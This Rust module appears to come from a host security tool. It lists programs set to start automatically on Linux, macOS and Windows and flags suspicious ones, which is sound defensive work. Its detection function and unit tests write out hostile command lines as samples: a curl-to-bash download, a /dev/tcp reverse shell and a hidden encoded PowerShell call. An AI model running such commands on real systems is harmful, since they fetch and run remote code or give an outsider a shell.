//! Everything set to start by itself. Malware has to be started again after a
//! restart, so this list is where it shows up.

use super::{alert, packaged, powershell, rows, signatures, Alert, Confidence::*, StartupItem};
use crate::perf::apps::file_name;
use crate::util::{file_mtime, home_dir, path_str, run, shq, CmdOut};
use std::path::{Path, PathBuf};
use std::time::Duration;

const T: Duration = Duration::from_secs(10);

fn id_of(kind: &str, defined_in: &str, name: &str, command: &str) -> String {
    use sha2::{Digest, Sha256};
    // The command is part of it, so an entry that changes counts as new.
    let h = Sha256::digest(format!("{kind}\0{defined_in}\0{name}\0{command}").as_bytes());
    hex::encode(&h[..10])
}

fn entry(kind: &str, name: &str, command: &str, defined_in: &str, system_wide: bool) -> StartupItem {
    let shown = super::mask_secrets(command);
    StartupItem {
        id: id_of(kind, defined_in, name, &shown),
        kind: kind.into(),
        name: name.into(),
        command: shown,
        defined_in: defined_in.into(),
        target: target_of(command),
        system_wide,
        modified: file_mtime(Path::new(defined_in)),
        ..Default::default()
    }
}

/// The program a command line starts.
fn target_of(command: &str) -> Option<String> {
    let c = command.trim().trim_start_matches(['-', '@', ':', '+', '!']);
    let first = if let Some(r) = c.strip_prefix('"') {
        r.split('"').next()?.to_string()
    } else if cfg!(windows) && c.to_ascii_lowercase().contains(".exe") {
        // Windows allows unquoted paths with spaces.
        c[..c.to_ascii_lowercase().find(".exe")? + 4].to_string()
    } else {
        c.split_whitespace().find(|w| *w != "env" && !w.ends_with("/env") && !w.contains('='))?.to_string()
    };
    let first = first.replace('\\', "/");
    crate::util::is_abs_path(&first).then_some(first)
}

pub fn list() -> Vec<StartupItem> {
    let mut v = if cfg!(target_os = "linux") {
        linux()
    } else if cfg!(target_os = "macos") {
        macos()
    } else {
        windows()
    };
    if !cfg!(windows) {
        v.extend(ssh_keys());
    }
    // Signed by whom, for programs that did not come with the system.
    let mut need: Vec<String> = v.iter().filter(|i| !i.packaged).filter_map(|i| i.target.clone()).collect();
    need.sort();
    need.dedup();
    let sig = signatures(&need);
    for i in &mut v {
        if let Some(s) = i.target.as_ref().and_then(|t| sig.get(t)) {
            i.signed = Some(s.clone());
            if s == "Apple" || s.starts_with("Microsoft") {
                i.packaged = true;
            }
        }
    }
    v.sort_by(|a, b| a.packaged.cmp(&b.packaged).then(a.kind.cmp(&b.kind)).then(a.name.to_lowercase().cmp(&b.name.to_lowercase())));
    let mut seen = std::collections::HashSet::new();
    v.retain(|i| seen.insert(i.id.clone()));
    v
}

// ------------------------------------------------------------------- Linux

fn files(dir: &Path) -> Vec<PathBuf> {
    let mut v: Vec<PathBuf> = std::fs::read_dir(dir).into_iter().flatten().flatten().map(|e| e.path()).collect();
    v.sort();
    v
}

fn ini<'a>(text: &'a str, key: &str) -> Option<&'a str> {
    text.lines().find_map(|l| l.trim().strip_prefix(key)?.trim_start().strip_prefix('=')).map(str::trim).filter(|s| !s.is_empty())
}

fn linux() -> Vec<StartupItem> {
    let home = home_dir();
    let mut v = Vec::new();

    // systemd: what is switched on is linked from a *.wants folder; also list unit
    // files someone added by hand.
    for (base, system) in [(PathBuf::from("/etc/systemd/system"), true), (PathBuf::from("/etc/systemd/user"), false), (home.join(".config/systemd/user"), false)] {
        let mut units: Vec<PathBuf> = Vec::new();
        for f in files(&base) {
            let name = f.file_name().unwrap_or_default().to_string_lossy().into_owned();
            if f.is_dir() {
                if name.ends_with(".wants") || name.ends_with(".requires") {
                    units.extend(files(&f));
                }
            } else if f.symlink_metadata().is_ok_and(|m| m.is_file()) {
                units.push(f);
            }
        }
        for u in units {
            let name = u.file_name().unwrap_or_default().to_string_lossy().into_owned();
            let timer = name.ends_with(".timer");
            if !(name.ends_with(".service") || timer) {
                continue;
            }
            let real = std::fs::canonicalize(&u).unwrap_or(u);
            let Ok(text) = std::fs::read_to_string(&real) else { continue };
            let command = if timer {
                let svc = ini(&text, "Unit").map(str::to_string).unwrap_or_else(|| name.replace(".timer", ".service"));
                std::fs::read_to_string(real.with_file_name(&svc)).ok().and_then(|t| ini(&t, "ExecStart").map(str::to_string)).unwrap_or(svc)
            } else {
                ini(&text, "ExecStart").unwrap_or("").to_string()
            };
            let mut e = entry(if timer { "Scheduled job" } else { "Service" }, &name, &command, &path_str(&real), system);
            e.packaged = ["/usr/lib/", "/lib/"].iter().any(|d| e.defined_in.starts_with(d)) || name.starts_with("snap.");
            v.push(e);
        }
    }

    for (dir, system) in [(home.join(".config/autostart"), false), (PathBuf::from("/etc/xdg/autostart"), true)] {
        for f in files(&dir).into_iter().filter(|f| f.extension().is_some_and(|e| e == "desktop")) {
            let Ok(text) = std::fs::read_to_string(&f) else { continue };
            if ini(&text, "Hidden") == Some("true") || ini(&text, "X-GNOME-Autostart-enabled") == Some("false") {
                continue;
            }
            let file = f.file_stem().unwrap_or_default().to_string_lossy().into_owned();
            v.push(entry("Login item", ini(&text, "Name").unwrap_or(&file), ini(&text, "Exec").unwrap_or(""), &path_str(&f), system));
        }
    }

    // cron
    if let CmdOut::Ok(s) = run("crontab", &["-l"], T) {
        for l in cron_lines(&s) {
            v.push(entry("Scheduled job", "Your crontab", l, "crontab -l", false));
        }
    }
    for f in std::iter::once(PathBuf::from("/etc/crontab")).chain(files(Path::new("/etc/cron.d"))) {
        let name = f.file_name().unwrap_or_default().to_string_lossy().into_owned();
        for l in cron_lines(&std::fs::read_to_string(&f).unwrap_or_default()) {
            v.push(entry("Scheduled job", &name, l, &path_str(&f), true));
        }
    }
    for d in ["hourly", "daily", "weekly", "monthly"] {
        for f in files(Path::new(&format!("/etc/cron.{d}"))) {
            let name = f.file_name().unwrap_or_default().to_string_lossy().into_owned();
            if name != ".placeholder" {
                v.push(entry("Scheduled job", &name, &path_str(&f), &path_str(&f), true));
            }
        }
    }
    if Path::new("/etc/rc.local").exists() {
        v.push(entry("Startup script", "rc.local", "/etc/rc.local", "/etc/rc.local", true));
    }

    let defined: Vec<String> = v.iter().filter(|i| !i.packaged && i.defined_in.starts_with("/etc/")).map(|i| i.defined_in.clone()).collect();
    let known = packaged(&defined);
    for i in &mut v {
        i.packaged = i.packaged || known.contains_key(&i.defined_in);
    }
    v
}

fn cron_lines(s: &str) -> Vec<&str> {
    s.lines().map(str::trim).filter(|l| !l.is_empty() && !l.starts_with('#') && l.starts_with(|c: char| c.is_ascii_digit() || c == '*' || c == '@')).collect()
}

fn ssh_keys() -> Vec<StartupItem> {
    let f = home_dir().join(".ssh/authorized_keys");
    let text = std::fs::read_to_string(&f).unwrap_or_default();
    text.lines()
        .map(str::trim)
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .map(|l| {
            let w: Vec<&str> = l.split_whitespace().collect();
            let i = w.iter().position(|x| x.starts_with("ssh-") || x.starts_with("ecdsa-") || x.starts_with("sk-")).unwrap_or(0);
            let name = w.get(i + 2..).map(|c| c.join(" ")).filter(|c| !c.is_empty()).unwrap_or_else(|| "unnamed key".into());
            // Its end is enough to tell keys apart.
            let key = w.get(i + 1).map(|k| &k[k.len().saturating_sub(12)..]).unwrap_or("");
            entry("SSH key", &name, &format!("may log in to this account ({} …{key})", w.get(i).unwrap_or(&"")), &path_str(&f), false)
        })
        .collect()
}

// ------------------------------------------------------------------- macOS

fn macos() -> Vec<StartupItem> {
    let home = home_dir();
    let mut v = Vec::new();
    for (dir, kind, system) in [
        (home.join("Library/LaunchAgents"), "Login item", false),
        (PathBuf::from("/Library/LaunchAgents"), "Login item", true),
        (PathBuf::from("/Library/LaunchDaemons"), "Service", true),
    ] {
        for f in files(&dir).into_iter().filter(|f| f.extension().is_some_and(|e| e == "plist")) {
            let path = path_str(&f);
            let CmdOut::Ok(json) = run("plutil", &["-convert", "json", "-o", "-", &path], T) else { continue };
            let Ok(p) = serde_json::from_str::<serde_json::Value>(&json) else { continue };
            if p["Disabled"] == true {
                continue;
            }
            let args: Vec<&str> = p["ProgramArguments"].as_array().into_iter().flatten().filter_map(|a| a.as_str()).collect();
            let prog = p["Program"].as_str().or(args.first().copied()).unwrap_or("");
            let rest = if args.len() > 1 { format!(" {}", args[1..].join(" ")) } else { String::new() };
            let stem = f.file_stem().unwrap_or_default().to_string_lossy().into_owned();
            let mut e = entry(kind, p["Label"].as_str().unwrap_or(&stem), &format!("{prog}{rest}"), &path, system);
            e.target = crate::util::is_abs_path(prog).then(|| prog.to_string());
            v.push(e);
        }
    }
    if let CmdOut::Ok(s) = run("crontab", &["-l"], T) {
        for l in cron_lines(&s) {
            v.push(entry("Scheduled job", "Your crontab", l, "crontab -l", false));
        }
    }
    v
}

// ----------------------------------------------------------------- Windows

fn windows() -> Vec<StartupItem> {
    let mut v = Vec::new();
    for (key, system) in [
        ("HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", false),
        ("HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce", false),
        ("HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", true),
        ("HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce", true),
        ("HKLM\\Software\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Run", true),
    ] {
        if let CmdOut::Ok(s) = run("reg", &["query", key], T) {
            for (name, cmd) in parse_reg(&s) {
                v.push(entry("Login item", &name, &expand_env(&cmd), key, system));
            }
        }
    }
    let menu = "Microsoft/Windows/Start Menu/Programs/Startup";
    for (dir, system) in [(home_dir().join("AppData/Roaming").join(menu), false), (PathBuf::from("C:/ProgramData").join(menu), true)] {
        for f in files(&dir).into_iter().filter(|f| f.file_name().is_some_and(|n| !n.eq_ignore_ascii_case("desktop.ini"))) {
            let p = path_str(&f);
            v.push(entry("Login item", file_name(&p), &p, &p, system));
        }
    }
    let tasks = "Get-ScheduledTask | Where-Object { $_.State -ne 'Disabled' -and $_.TaskPath -notlike '\\Microsoft\\*' } | ForEach-Object { [pscustomobject]@{ n=$_.TaskName; p=$_.TaskPath; c=(($_.Actions | ForEach-Object { \"$($_.Execute) $($_.Arguments)\" }) -join '; ') } }";
    for t in powershell(tasks).map(rows).unwrap_or_default() {
        let s = |k: &str| t[k].as_str().unwrap_or("").to_string();
        v.push(entry("Scheduled job", &s("n"), &expand_env(s("c").trim()), &format!("Task Scheduler {}{}", s("p"), s("n")), true));
    }
    let services = "Get-CimInstance Win32_Service -Filter \"StartMode='Auto'\" | Select-Object @{n='n';e={$_.DisplayName}},@{n='k';e={$_.Name}},@{n='c';e={$_.PathName}}";
    for t in powershell(services).map(rows).unwrap_or_default() {
        let s = |k: &str| t[k].as_str().unwrap_or("").to_string();
        let mut e = entry("Service", &s("n"), &s("c"), &format!("Services {}", s("k")), true);
        e.packaged = s("c").trim_start_matches('"').to_ascii_lowercase().starts_with("c:\\windows\\");
        v.push(e);
    }
    v
}

/// `    Name    REG_SZ    command` lines from `reg query`.
fn parse_reg(s: &str) -> Vec<(String, String)> {
    s.lines()
        .filter_map(|l| {
            let l = l.strip_prefix("    ")?;
            let (name, rest) = l.split_once("    REG_")?;
            let (_, value) = rest.split_once("    ")?;
            Some((name.trim().to_string(), value.trim().to_string()))
        })
        .collect()
}

/// `%LOCALAPPDATA%\x` to a real path.
fn expand_env(s: &str) -> String {
    let parts: Vec<&str> = s.split('%').collect();
    if parts.len() < 3 {
        return s.to_string();
    }
    let mut out = parts[0].to_string();
    let mut i = 1;
    while i < parts.len() {
        match std::env::var(parts[i]) {
            Ok(v) if i + 1 < parts.len() => {
                out += &v;
                out += parts[i + 1];
                i += 2;
            }
            _ => {
                out += "%";
                out += parts[i];
                i += 1;
            }
        }
    }
    out
}

// ------------------------------------------------------------------ alerts

/// Command lines that download and run something, or hide what they do.
pub(crate) fn sneaky(command: &str) -> Option<&'static str> {
    let c = command.to_ascii_lowercase();
    let piped = ["| sh", "|sh", "| bash", "|bash", "| sudo", "| python", "|python", "| iex", "|iex"].iter().any(|p| c.contains(p));
    if piped && ["curl", "wget", "base64", "fetch ", "iwr", "downloadstring"].iter().any(|d| c.contains(d)) {
        return Some("downloads or decodes something and runs it at once");
    }
    if c.contains("/dev/tcp/") || (c.contains("nc ") && c.contains(" -e ")) {
        return Some("opens a connection that gives someone else control (a reverse shell)");
    }
    let ps = c.contains("powershell") || c.contains("pwsh");
    if ps && (c.contains(" -enc") || c.contains("frombase64string") || c.contains("downloadstring")) {
        return Some("runs a hidden, encoded PowerShell command");
    }
    if c.contains("mshta http") || (c.contains("regsvr32") && c.contains("http")) {
        return Some("runs a script straight from the internet");
    }
    None
}

pub fn alerts(items: &[StartupItem]) -> Vec<Alert> {
    let mut out = Vec::new();
    for i in items {
        let show = if i.defined_in.starts_with('/') { format!("cat {}", shq(&i.defined_in)) } else if cfg!(windows) { "# Task Manager > Startup apps, or Task Scheduler".into() } else { i.defined_in.clone() };
        let off = match (i.kind.as_str(), cfg!(target_os = "linux")) {
            ("Service" | "Scheduled job", true) if i.defined_in.contains("/systemd/") => Some(format!("{} disable --now {}", if i.system_wide { "sudo systemctl" } else { "systemctl --user" }, shq(&i.name))),
            ("Login item", true) => Some(format!("rm {}", shq(&i.defined_in))),
            (_, true) if i.defined_in == "crontab -l" => Some("crontab -e   # and delete the line".into()),
            _ => None,
        };
        let add = |a: Alert| {
            let mut a = a.saw("Starts", i.command.clone()).saw("Set up in", i.defined_in.clone()).saw("Signed by", i.signed.clone().unwrap_or_default()).inspect(show.clone());
            a.remove = off.clone();
            a
        };
        if let Some(what) = sneaky(&i.command) {
            out.push(add(alert(format!("startup.sneaky:{}", i.id), High, format!("\"{}\" starts by itself and {what}", i.name), "Normal programs are installed first and then started from their own file. This is a common trick to bring malware back after a restart.")));
            continue;
        }
        let Some(t) = &i.target else { continue };
        if let Some(place) = super::processes::odd_place(t) {
            out.push(add(alert(format!("startup.place:{}", i.id), High, format!("\"{}\" starts a program from an unusual place", i.name), format!("It starts {t} from {place}. Nothing that should start every time belongs there."))));
            continue;
        }
        let hidden = t.split('/').any(|c| c.starts_with('.') && c.len() > 1 && !matches!(c, ".local" | ".cargo" | ".config" | ".nvm" | ".asdf" | ".dotnet" | ".docker" | ".bun" | ".deno" | ".pyenv" | ".rbenv" | ".volta" | ".npm-global"));
        if hidden && !i.packaged {
            out.push(add(alert(format!("startup.hidden:{}", i.id), Medium, format!("\"{}\" starts a program from a hidden folder", i.name), "Some programs keep themselves in hidden folders, and so does malware. Check whether you know this one.")));
        }
        #[cfg(unix)]
        if i.system_wide && !i.packaged {
            use std::os::unix::fs::MetadataExt;
            if let Ok(m) = std::fs::metadata(t) {
                if m.uid() != 0 && m.is_file() {
                    out.push(add(alert(format!("startup.writable:{}", i.id), Medium, format!("\"{}\" runs a program that a normal user can change", i.name), format!("If it runs with full rights, anything that gets into your account could change {t} and take over the whole computer. Common for services you set up yourself.")).saw("Program", t.clone())));
                }
            }
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn commands() {
        assert!(sneaky("* * * * * curl -s http://x/y.sh | bash").is_some());
        assert!(sneaky("bash -c 'bash -i >& /dev/tcp/1.2.3.4/44 0>&1'").is_some());
        assert!(sneaky("powershell -w hidden -enc SQBFAFgA").is_some());
        assert!(sneaky("/usr/bin/backup --to curl-mirror").is_none());
        assert!(sneaky("17 * * * * root cd / && run-parts --report /etc/cron.hourly").is_none());
        assert_eq!(target_of("-/usr/bin/env X=1 /opt/a/b --c").as_deref(), Some("/opt/a/b"));
        assert_eq!(target_of("gnome-keyring-daemon --start"), None);
        assert_eq!(target_of("\"/opt/My App/x\" -q").as_deref(), Some("/opt/My App/x"));
    }

    #[test]
    fn flags_and_ids() {
        let bad = entry("Login item", "Updater", "/tmp/.u/run", "/home/a/.config/autostart/u.desktop", false);
        let ok = entry("Login item", "Slack", "/usr/bin/slack -u", "/home/a/.config/autostart/slack.desktop", false);
        let a = alerts(&[bad.clone(), ok]);
        assert_eq!(a.len(), 1);
        assert_eq!(a[0].confidence, High);
        let changed = entry("Login item", "Updater", "/usr/bin/updater", "/home/a/.config/autostart/u.desktop", false);
        assert_ne!(bad.id, changed.id, "a changed command counts as new");
    }

    #[test]
    fn registry() {
        let r = parse_reg("\r\nHKEY_CURRENT_USER\\Software\\Run\r\n    OneDrive    REG_SZ    \"C:\\x\\OneDrive.exe\" /background\r\n    My App    REG_EXPAND_SZ    %A%\\b.exe\r\n");
        assert_eq!(r[0], ("OneDrive".into(), "\"C:\\x\\OneDrive.exe\" /background".into()));
        assert_eq!(r[1].0, "My App");
        assert_eq!(expand_env("100% sure"), "100% sure");
    }
}
